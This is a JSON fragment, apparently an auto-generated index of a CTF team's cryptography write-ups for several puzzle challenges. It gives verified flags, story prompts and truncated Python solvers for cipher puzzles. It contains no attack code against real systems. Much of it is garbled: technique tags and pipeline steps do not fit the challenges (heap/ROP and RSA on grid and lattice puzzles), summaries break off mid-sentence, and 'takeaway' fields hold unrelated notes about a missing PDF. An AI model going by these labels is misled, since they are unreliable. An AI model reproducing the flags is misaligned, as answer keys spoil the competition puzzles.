    "objective": "Salt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory notebook. The surviving pages contain mathematical observations that appear unrelated, yet each experiment was part of a deliberate sequence.",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview `Salt Lake Cipher` is a three-stage chained cryptanalytic puzzle: 1. Stage 1 — Outer Laboratory Notebook (`A01`–`A44` → Page 45): 44 sequential mathematical/cryptanalytic puzzles encrypted under an HMAC-SHA256 counter-mode stream cipher. Each page's key is `SHA256(canonical_json(prev_result))`. Page 45 reveals an ASCII archive token used to decrypt and zlib-inflate `sealed_archive` into `Salt Lake Cipher.json` (106,681 bytes). 2.",
    "keySteps": [
      "Challenge Description: > Salt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory note",
      "Solution: #### Challenge Overview `Salt Lake Cipher` is a three-stage chained cryptanalytic puzzle: 1. Stage 1 — Outer Laboratory Notebook (`A01`–`A44` → Page 45): 44 sequential ma",
      "C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not present in `.user_uploaded/` or the scratch directory. Formatting follo"
    ],
    "codeSnippet": "[+] Folio 18.0 (Integer Lifts): 22,-24,29,20,-4,-1,10,-11\n[+] Folio 18.1 (Latent Channel): 789|GAGDCDEAGCGAEAGDDCGAGCGAEGAGCBDAGCGAGCBFFCDAEAAGCGGAEGAGAEGAGAEEAGAGAEGEAEGAAEDCDAEEGAGAEEAGCBAEGAEEGGCHCDEAGAEHBFGC\n\n[!!!] FOLIO 19 (TERMINAL FLAG):\nBYPASS_CTF{7h3_7ru7h_5urv1v35_7h3_f1r3}",
    "takeaway": "1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not present in `.user_uploaded/` or the scratch directory. Formatting followed the exact Markdown template provided in the prompt instructions. 2.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "AES-GCM",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Salt Lake Cipher"
      }
    ],
    "markdown": "# Salt Lake Cipher\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** AES-GCM, Lattice / LLL, RSA, GF(2) / Linear Algebra\n\n## Challenge Description\n> Salt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory notebook. The\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Cryptography/salt lake cipher/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/salt%20lake%20cipher)\n- **Key Artifacts:** `Salt_Lake_Cipher.json`, `inner-solver-output.txt`, `outer-solver-output.txt`\n\n## Challenge Overview & Key Insight\nSalt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory notebook. The surviving pages contain mathematical observations that appear unrelated, yet each experiment was part of a deliberate sequence.\n\n**Recon & Observations:** Analyzed provided Cryptography artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `Salt Lake Cipher` is a three-stage chained cryptanalytic puzzle: 1. Stage 1 — Outer Laboratory Notebook (`A01`–`A44` → Page 45): 44 sequential mathematical/cryptanalytic puzzles encrypted under an HMAC-SHA256 counter-mode stream cipher. Each page's key is `SHA256(canonical_json(prev_result))`. Page 45 reveals an ASCII archive token used to decrypt and zlib-inflate `sealed_archive` into `Salt Lake Cipher.json` (106,681 bytes). 2.\n\n1. Challenge Description: > Salt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory note\n2. Solution: #### Challenge Overview `Salt Lake Cipher` is a three-stage chained cryptanalytic puzzle: 1. Stage 1 — Outer Laboratory Notebook (`A01`–`A44` → Page 45): 44 sequential ma\n3. C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not present in `.user_uploaded/` or the scratch directory. Formatting follo\n\n## Key Commands / Script\n```python\n[+] Folio 18.0 (Integer Lifts): 22,-24,29,20,-4,-1,10,-11\n[+] Folio 18.1 (Latent Channel): 789|GAGDCDEAGCGAEAGDDCGAGCGAEGAGCBDAGCGAGCBFFCDAEAAGCGGAEGAGAEGAGAEEAGAGAEGEAEGAAEDCDAEEGAGAEEAGCBAEGAEEGGCHCDEAGAEHBFGC\n\n[!!!] FOLIO 19 (TERMINAL FLAG):\nBYPASS_CTF{7h3_7ru7h_5urv1v35_7h3_f1r3}\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_7ru7h_5urv1v35_7h3_f1r3}\n```\n\n## Takeaway\n1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not present in `.user_uploaded/` or the scratch directory. Formatting followed the exact Markdown template provided in the prompt instructions. 2.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/salt%20lake%20cipher",
    "artifactLabel": "artifacts/Cryptography/salt lake cipher/",
    "artifactFiles": [
      "Salt_Lake_Cipher.json",
      "inner-solver-output.txt",
      "outer-solver-output.txt"
    ]
  },
  {
    "id": "cryptography-the-broken-compass",
    "slug": "the-broken-compass",
    "title": "The Broken Compass",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{IT_WAS_TURNING_GRILLE_CIPHER_007}",
    "techniques": [
      "VCD / Logic Trace",
      "ELF / Binary RE",
      "SAT / Z3 Solver"
    ],
    "summary": "Approach-First Classical Cryptanalysis: 20×20 Fleissner Turning-Grille Jigsaw Reconstruction, 4-Orbit Scar Recovery & Three-Burst Dial Decoding",
    "objective": "The Broken Compass is a self-contained offline HTML cryptanalysis workbench (The_Broken_Compass.html, 44,815 bytes) modeling a shattered 20×20 Fleissner turning grille, two conflicting compass dials (WREN vs. MOTH), and three intercepted 20×20 character grids (EMBER, QUARRY, CACHE).",
    "triage": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "approach": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "keySteps": [
      "Executive Summary: The Broken Compass is a self-contained offline HTML cryptanalysis workbench (The_Broken_Compass.html, 44,815 bytes) modeling a shattered 20×20 Fleissner turning grille, two conflic",
      "Grille Assembly & 4-Orbit Invariant Recovery: The journal rules specify that the copper rivet on REED sits at upper-left (0,0), dark 'F' marks belong exclusively on the outer 20×20 frame boundary,...",
      "Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding.",
      "Lessons Learned & Hardening: Exploit Classical Invariants: Classical turning grilles enforce an exact 1-per-4-orbit aperture invariant that turns missing/damaged cells into deterministic algebraic..."
    ],
    "codeSnippet": "",
    "takeaway": "Exploit Classical Invariants: Classical turning grilles enforce an exact 1-per-4-orbit aperture invariant that turns missing/damaged cells into deterministic algebraic deductions once geometry is fixed.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "VCD / Logic Trace",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "ELF / Binary RE",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Broken Compass"
      }
    ],
    "markdown": "# The Broken Compass\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** VCD / Logic Trace, ELF / Binary RE, SAT / Z3 Solver\n\n## Challenge Description\n> Approach-First Classical Cryptanalysis: 20×20 Fleissner Turning-Grille Jigsaw Reconstruction, 4-Orbit Scar Recovery & Three-Burst Dial Decoding\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nThe Broken Compass is a self-contained offline HTML cryptanalysis workbench (The_Broken_Compass.html, 44,815 bytes) modeling a shattered 20×20 Fleissner turning grille, two conflicting compass dials (WREN vs. MOTH), and three intercepted 20×20 character grids (EMBER, QUARRY, CACHE).\n\n**Recon & Observations:** Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Step-by-Step Approach / Exploit / Math\nFigure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n1. Executive Summary: The Broken Compass is a self-contained offline HTML cryptanalysis workbench (The_Broken_Compass.html, 44,815 bytes) modeling a shattered 20×20 Fleissner turning grille, two conflic\n2. Grille Assembly & 4-Orbit Invariant Recovery: The journal rules specify that the copper rivet on REED sits at upper-left (0,0), dark 'F' marks belong exclusively on the outer 20×20 frame boundary,...\n3. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding.\n4. Lessons Learned & Hardening: Exploit Classical Invariants: Classical turning grilles enforce an exact 1-per-4-orbit aperture invariant that turns missing/damaged cells into deterministic algebraic...\n\n## Verified Flag\n```text\nBYPASS_CTF{IT_WAS_TURNING_GRILLE_CIPHER_007}\n```\n\n## Takeaway\nExploit Classical Invariants: Classical turning grilles enforce an exact 1-per-4-orbit aperture invariant that turns missing/damaged cells into deterministic algebraic deductions once geometry is fixed.\n"
  },
  {
    "id": "cryptography-the-last-ration",
    "slug": "the-last-ration",
    "title": "The Last Ration",
    "category": "Cryptography",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS{the_last_ration_off_western_avenue_8d168f7023313690cb5ae2066e48d87c}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Heap / ROP Pwn"
    ],
    "summary": "Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discrepancies li",
    "objective": "Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discrepancies lies the last surviving transmission.",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview `salt_lake.py` implements a multi-party hidden number problem (HNP) combined with projective ticket aliasing. Three dispatchers share 64 secret 2-byte core values and each holds 8 independent 2-byte local values. Each dispatcher publishes its 72 ticket labels after applying an independent Möbius transformation over $\\mathbb{F}_{2^{31}-1}$ and shuffling them, along with 26 truncated linear combinations (receipts) over a distinct 61-bit prime modulus.",
    "keySteps": [
      "1. The Last Ration: Points: 200 Author: `jasuskixd`",
      "Challenge Description: > Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discre",
      "Solution: #### Challenge Overview `salt_lake.py` implements a multi-party hidden number problem (HNP) combined with projective ticket aliasing. Three dispatchers share 64 secret 2-",
      "C. Missing Information: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation. 2. Official Challenge Category: The prompt for The Last Ration did n"
    ],
    "codeSnippet": "import json\nimport random\n\nTAG_FIELD = 2147483647\nSCRATCH = \"/home/gulshan-yadav/.gemini/antigravity/brain/ece0c1ac-58b3-48f7-bc18-f5452e892df8/scratch\"\n\nwith open(f\"{SCRATCH}/last_ration/quarantine_receipts.json\") as f:\n    data = json.load(f)\n\ndisp = data[\"dispatchers\"]\nt0, t1, t2 = disp[0][\"tickets\"], disp[1][\"tickets\"], disp[2][\"tickets\"]\n\ndef modinv(x, p=TAG_FIELD):\n    return pow(x % p, p - 2, p)\n\ndef cross_ratio(x1, x2, x3, x4, p=TAG_FIELD):\n    num = ((x1 - x3) * (x2 - x4)) % p\n    den = ((x1 - x4) * (x2 - x3)) % p\n    return (num * modinv(den, p)) % p\n\ndef mobius_from_3(xs, ys, p=TAG_FIELD):\n    def to_01inf(p1, p2, p3):\n        a = (p2 - p3) % p\n        b = (-p1 * a) % p\n        c = (p2 - p1) % p\n        d = (-p3 * c) % p\n        return (a, b, c, d)\n    def inv_m(m):\n        a, b, c, d = m\n        return (d, (-b) % p, (-c) % p, a)\n    def mul_m(m1, m2):\n        a1, b1, c1, d1 = m1\n        a2, b2, c2, d2 = m2\n        return (\n            (a1*a2 + b1*c2) % p,\n            (a1*b2 + b1*d2) % p,\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation. 2. Official Challenge Category: The prompt for The Last Ration did not explicitly state the competition category (only title, points `200`, author...",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Last Ration"
      }
    ],
    "markdown": "# The Last Ration\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Heap / ROP Pwn\n\n## Challenge Description\n> Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discrepancies li\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Cryptography/last ration/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/last%20ration)\n- **Key Artifacts:** `align.py`, `alignment.log`, `build_lattice.py`, `decrypt.py`, `last_ration_replay.zip`\n\n## Challenge Overview & Key Insight\nSalt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discrepancies lies the last surviving transmission.\n\n**Recon & Observations:** Analyzed provided Cryptography artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `salt_lake.py` implements a multi-party hidden number problem (HNP) combined with projective ticket aliasing. Three dispatchers share 64 secret 2-byte core values and each holds 8 independent 2-byte local values. Each dispatcher publishes its 72 ticket labels after applying an independent Möbius transformation over $\\mathbb{F}_{2^{31}-1}$ and shuffling them, along with 26 truncated linear combinations (receipts) over a distinct 61-bit prime modulus.\n\n1. 1. The Last Ration: Points: 200 Author: `jasuskixd`\n2. Challenge Description: > Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discre\n3. Solution: #### Challenge Overview `salt_lake.py` implements a multi-party hidden number problem (HNP) combined with projective ticket aliasing. Three dispatchers share 64 secret 2-\n4. C. Missing Information: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation. 2. Official Challenge Category: The prompt for The Last Ration did n\n\n## Key Commands / Script\n```python\nimport json\nimport random\n\nTAG_FIELD = 2147483647\nSCRATCH = \"/home/gulshan-yadav/.gemini/antigravity/brain/ece0c1ac-58b3-48f7-bc18-f5452e892df8/scratch\"\n\nwith open(f\"{SCRATCH}/last_ration/quarantine_receipts.json\") as f:\n    data = json.load(f)\n\ndisp = data[\"dispatchers\"]\nt0, t1, t2 = disp[0][\"tickets\"], disp[1][\"tickets\"], disp[2][\"tickets\"]\n\ndef modinv(x, p=TAG_FIELD):\n    return pow(x % p, p - 2, p)\n\ndef cross_ratio(x1, x2, x3, x4, p=TAG_FIELD):\n    num = ((x1 - x3) * (x2 - x4)) % p\n    den = ((x1 - x4) * (x2 - x3)) % p\n    return (num * modinv(den, p)) % p\n\ndef mobius_from_3(xs, ys, p=TAG_FIELD):\n    def to_01inf(p1, p2, p3):\n        a = (p2 - p3) % p\n        b = (-p1 * a) % p\n        c = (p2 - p1) % p\n        d = (-p3 * c) % p\n        return (a, b, c, d)\n    def inv_m(m):\n        a, b, c, d = m\n        return (d, (-b) % p, (-c) % p, a)\n    def mul_m(m1, m2):\n        a1, b1, c1, d1 = m1\n        a2, b2, c2, d2 = m2\n        return (\n            (a1*a2 + b1*c2) % p,\n            (a1*b2 + b1*d2) % p,\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS{the_last_ration_off_western_avenue_8d168f7023313690cb5ae2066e48d87c}\n```\n\n## Takeaway\n1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation. 2. Official Challenge Category: The prompt for The Last Ration did not explicitly state the competition category (only title, points `200`, author...\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/last%20ration",
    "artifactLabel": "artifacts/Cryptography/last ration/",
    "artifactFiles": [
      "align.py",
      "alignment.log",
      "build_lattice.py",
      "decrypt.py",
      "last_ration_replay.zip"
    ]
  },
  {
    "id": "cryptography-the-shifting-transmission",
    "slug": "the-shifting-transmission",
    "title": "The Shifting Transmission",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{ashes_remember_every_footstep_through_the_snow}",
    "techniques": [
      "RSA",
      "DSP / Audio",
      "SAT / Z3 Solver"
    ],
    "summary": "The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged transmission ex",
    "objective": "The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged transmission exposures remain in a recovered recording. Their order has been lost, some orientations are uncertain, and most of their symbols are missing. > > The archive preserves one final encrypted transmission.",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview The challenge provides a 65-second Motion JPEG AVI video containing an intro sequence, protocol instructions, ten damaged 5×5 cipher plates (\"exposures\"), and a 40-character encrypted message. Eight of the ten exposures represent genuine states of a single 5×5 keyed alphabet (`I` and `J` merged as `I`) undergoing a fixed sequence of adjacent row swaps; two exposures are corrupted decoys, and several plates lack an orientation marker.",
    "keySteps": [
      "Challenge Description: > The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged trans",
      "Solution: #### Challenge Overview The challenge provides a 65-second Motion JPEG AVI video containing an intro sequence, protocol instructions, ten damaged 5×5 cipher plates (\"expo",
      "Step 1: find column-compatible 8-plate subsets and rotations: names = list(raw_plates.keys()) by_name = { n: [(k, rot(g, k))] if k is not None else [(rk, rot(g, rk)) for rk in range(4)] for n, (g,...",
      "Step 2: assign the 8 oriented plates to states[0..7]: p_names = [n for n, _, _ in chosen] p_items = [list(g.items()) for _, _, g in chosen] for perm in itertools.permutations(range(8)):...",
      "Step 3: decrypt ciphertext: ct = 'QYUOYXOFOFROXOGFXPSKNFYFOIFWCNKEUFUOVAKN' pt = [] for idx, ch in enumerate(ct): grid = [master[r] for r in states[(idx // 5) % 8]] for r in range(5): for c in range"
    ],
    "codeSnippet": "import itertools\n\ndef rot(d, k):\n    for _ in range(k % 4):\n        d = {(c, 4 - r): ch for (r, c), ch in d.items()}\n    return d\n\ndef parse_grid(rows):\n    return {\n        (r, c): ch\n        for r, row in enumerate(rows)\n        for c, ch in enumerate(row)\n        if ch != '.'\n    }\n\nraw_plates = {\n    'G9': (parse_grid(['Z..W.', '.E...', 'G...C', '.....', '.B...']), 1),\n    'M1': (parse_grid(['..B..', '.R...', 'C....', 'I...H', '.....']), None),\n    'W2': (parse_grid(['.....', '....N', '.....', '....L', '..XVK']), None),\n    'Q3': (parse_grid(['...O.', '...T.', '.X.V.', '.P...', 'L....']), 1),\n    'H5': (parse_grid(['..B..', '...A.', 'C..G.', '.T..M', '...Z.']), None),\n    'K6': (parse_grid(['...N.', '.....', '...C.', '.E...', '..ZF.']), None),\n    'F2': (parse_grid(['.Z...', '.....', '...QP', '...D.', '...B.']), 1),\n    'B7': (parse_grid(['.....', 'M..I.', '.....', 'S....', '..B.V']), None),\n    'C3': (parse_grid(['O....', '.E...', 'Z....', '...V.', '...YN']), None),\n    'D8': (parse_grid(['....Z', '....U', '.V...', 'S....', '....F']), 0),\n}\n\nstates = [\n    [0, 1, 2, 3, 4],\n    [1, 0, 2, 3, 4],\n    [1, 2, 0, 3, 4],\n    [1, 2, 3, 0, 4],\n    [1, 2, 3, 4, 0],\n    [2, 1, 3, 4, 0],\n    [2, 3, 1, 4, 0],\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "The following items are unavailable from this conversation and should be recovered manually if needed for the final team PDF: 1. Official challenge category label for The Shifting Transmission (not included in the prompt text). 3.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "DSP / Audio",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Shifting Transmission"
      }
    ],
    "markdown": "# The Shifting Transmission\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** RSA, DSP / Audio, SAT / Z3 Solver\n\n## Challenge Description\n> The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged transmission ex\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Cryptography/shifting transmission/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/shifting%20transmission)\n- **Key Artifacts:** `The_Shifting_Transmission.avi`, `solve.py`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\nThe Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged transmission exposures remain in a recovered recording. Their order has been lost, some orientations are uncertain, and most of their symbols are missing. > > The archive preserves one final encrypted transmission.\n\n**Recon & Observations:** Analyzed provided Cryptography artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview The challenge provides a 65-second Motion JPEG AVI video containing an intro sequence, protocol instructions, ten damaged 5×5 cipher plates (\"exposures\"), and a 40-character encrypted message. Eight of the ten exposures represent genuine states of a single 5×5 keyed alphabet (`I` and `J` merged as `I`) undergoing a fixed sequence of adjacent row swaps; two exposures are corrupted decoys, and several plates lack an orientation marker.\n\n1. Challenge Description: > The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged trans\n2. Solution: #### Challenge Overview The challenge provides a 65-second Motion JPEG AVI video containing an intro sequence, protocol instructions, ten damaged 5×5 cipher plates (\"expo\n3. Step 1: find column-compatible 8-plate subsets and rotations: names = list(raw_plates.keys()) by_name = { n: [(k, rot(g, k))] if k is not None else [(rk, rot(g, rk)) for rk in range(4)] for n, (g,...\n4. Step 2: assign the 8 oriented plates to states[0..7]: p_names = [n for n, _, _ in chosen] p_items = [list(g.items()) for _, _, g in chosen] for perm in itertools.permutations(range(8)):...\n5. Step 3: decrypt ciphertext: ct = 'QYUOYXOFOFROXOGFXPSKNFYFOIFWCNKEUFUOVAKN' pt = [] for idx, ch in enumerate(ct): grid = [master[r] for r in states[(idx // 5) % 8]] for r in range(5): for c in range\n\n## Key Commands / Script\n```python\nimport itertools\n\ndef rot(d, k):\n    for _ in range(k % 4):\n        d = {(c, 4 - r): ch for (r, c), ch in d.items()}\n    return d\n\ndef parse_grid(rows):\n    return {\n        (r, c): ch\n        for r, row in enumerate(rows)\n        for c, ch in enumerate(row)\n        if ch != '.'\n    }\n\nraw_plates = {\n    'G9': (parse_grid(['Z..W.', '.E...', 'G...C', '.....', '.B...']), 1),\n    'M1': (parse_grid(['..B..', '.R...', 'C....', 'I...H', '.....']), None),\n    'W2': (parse_grid(['.....', '....N', '.....', '....L', '..XVK']), None),\n    'Q3': (parse_grid(['...O.', '...T.', '.X.V.', '.P...', 'L....']), 1),\n    'H5': (parse_grid(['..B..', '...A.', 'C..G.', '.T..M', '...Z.']), None),\n    'K6': (parse_grid(['...N.', '.....', '...C.', '.E...', '..ZF.']), None),\n    'F2': (parse_grid(['.Z...', '.....', '...QP', '...D.', '...B.']), 1),\n    'B7': (parse_grid(['.....', 'M..I.', '.....', 'S....', '..B.V']), None),\n    'C3': (parse_grid(['O....', '.E...', 'Z....', '...V.', '...YN']), None),\n    'D8': (parse_grid(['....Z', '....U', '.V...', 'S....', '....F']), 0),\n}\n\nstates = [\n    [0, 1, 2, 3, 4],\n    [1, 0, 2, 3, 4],\n    [1, 2, 0, 3, 4],\n    [1, 2, 3, 0, 4],\n    [1, 2, 3, 4, 0],\n    [2, 1, 3, 4, 0],\n    [2, 3, 1, 4, 0],\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{ashes_remember_every_footstep_through_the_snow}\n```\n\n## Takeaway\nThe following items are unavailable from this conversation and should be recovered manually if needed for the final team PDF: 1. Official challenge category label for The Shifting Transmission (not included in the prompt text). 3.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/shifting%20transmission",
    "artifactLabel": "artifacts/Cryptography/shifting transmission/",
    "artifactFiles": [
      "The_Shifting_Transmission.avi",
      "solve.py",
      "solver-output.txt"
    ]
  },
  {
    "id": "cryptography-the-vaccine-courier",
    "slug": "the-vaccine-courier",
    "title": "The Vaccine Courier",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{50m3wh3r3_83y0nd_7h3_w4ll}",
    "techniques": [
      "Reed-Solomon / ECC",
      "RANSAC"
    ],
    "summary": "Approach-First Cryptographic & Error-Correction Analysis: VAC4 Container Triage, Multi-ECC Record Recovery, F_257 RANSAC/RS & 22-Page Chained Notebook Decryption",
    "objective": "The Vaccine Courier packages a multi-layer error-correcting and cryptographic transport problem inside a 139,188-byte binary container (The_Vaccine_Courier.dat / media_1798571959905_ba13bcc4.dat). An approach-first workflow begins with non-destructive container triage: verifying the VAC4 magic header, uint32le payload length (139,180 bytes), SHA-256 digest, and embedded JSON structure (records[0..4] and...",
    "triage": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.",
    "approach": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.",
    "keySteps": [
      "Executive Summary: The Vaccine Courier packages a multi-layer error-correcting and cryptographic transport problem inside a 139,188-byte binary container (The_Vaccine_Courier.dat / media_179857195990",
      "Record Recovery & Chained Decryption Pipeline: 3.1 Container Triage & Integrity Verification",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.",
      "Lessons Learned & Hardening: Container Integrity Checks: Always validate container magic bytes, explicit length prefixes (uint32le), and SHA-256 digests in read-only mode before parsing embedded..."
    ],
    "codeSnippet": "",
    "takeaway": "Container Integrity Checks: Always validate container magic bytes, explicit length prefixes (uint32le), and SHA-256 digests in read-only mode before parsing embedded JSON or binary payloads.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RANSAC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Vaccine Courier"
      }
    ],
    "markdown": "# The Vaccine Courier\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Reed-Solomon / ECC, RANSAC\n\n## Challenge Description\n> Approach-First Cryptographic & Error-Correction Analysis: VAC4 Container Triage, Multi-ECC Record Recovery, F_257 RANSAC/RS & 22-Page Chained Notebook Decryption\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nThe Vaccine Courier packages a multi-layer error-correcting and cryptographic transport problem inside a 139,188-byte binary container (The_Vaccine_Courier.dat / media_1798571959905_ba13bcc4.dat). An approach-first workflow begins with non-destructive container triage: verifying the VAC4 magic header, uint32le payload length (139,180 bytes), SHA-256 digest, and embedded JSON structure (records[0..4] and...\n\n**Recon & Observations:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.\n\n## Step-by-Step Approach / Exploit / Math\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.\n\n1. Executive Summary: The Vaccine Courier packages a multi-layer error-correcting and cryptographic transport problem inside a 139,188-byte binary container (The_Vaccine_Courier.dat / media_179857195990\n2. Record Recovery & Chained Decryption Pipeline: 3.1 Container Triage & Integrity Verification\n3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): 